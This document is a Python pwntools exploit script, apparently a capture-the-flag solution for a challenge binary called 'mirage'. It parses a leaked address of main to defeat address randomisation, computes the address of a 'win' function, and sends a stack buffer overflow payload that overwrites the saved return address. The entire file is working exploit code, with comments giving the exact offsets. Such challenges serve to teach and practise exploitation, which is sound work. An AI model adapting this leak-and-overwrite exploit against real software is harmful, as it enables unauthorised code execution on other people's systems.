#!/usr/bin/env python3
from pwn import *
import os

context.binary = exe = ELF('./mirage', checksec=False)
context.log_level = 'info'

if os.environ.get('REMOTE'):
    host, port = os.environ['REMOTE'].split(':')
    io = remote(host, int(port))
else:
    io = process(['./mirage'])

# main leaks &main xor (TracerPid_nonzero * 0x40) as "main@0x...."
io.recvuntil(b'main@')
leak = int(io.recvline().strip(), 16)
log.info(f'leaked (main xor tracerpid*0x40) = {hex(leak)}')

# Not under ptrace here, so TracerPid==0 -> leak == &main directly.
main_addr = leak
base = main_addr - exe.symbols['main']
win_addr = base + exe.symbols['win']
log.info(f'base = {hex(base)}')
log.info(f'win  = {hex(win_addr)}')

io.recvuntil(b'input:\n')

# second read() writes 0x100 bytes starting at rsp+0x100, while the
# saved rbx/rbp/retaddr sit at rsp+0x148/0x150/0x158 -> offset 0x58
# into this read's buffer is the return address.
payload = b'A' * 0x58
payload += p64(win_addr)

io.send(payload)

out = io.recvall(timeout=3)
print(out.decode(errors='replace'))
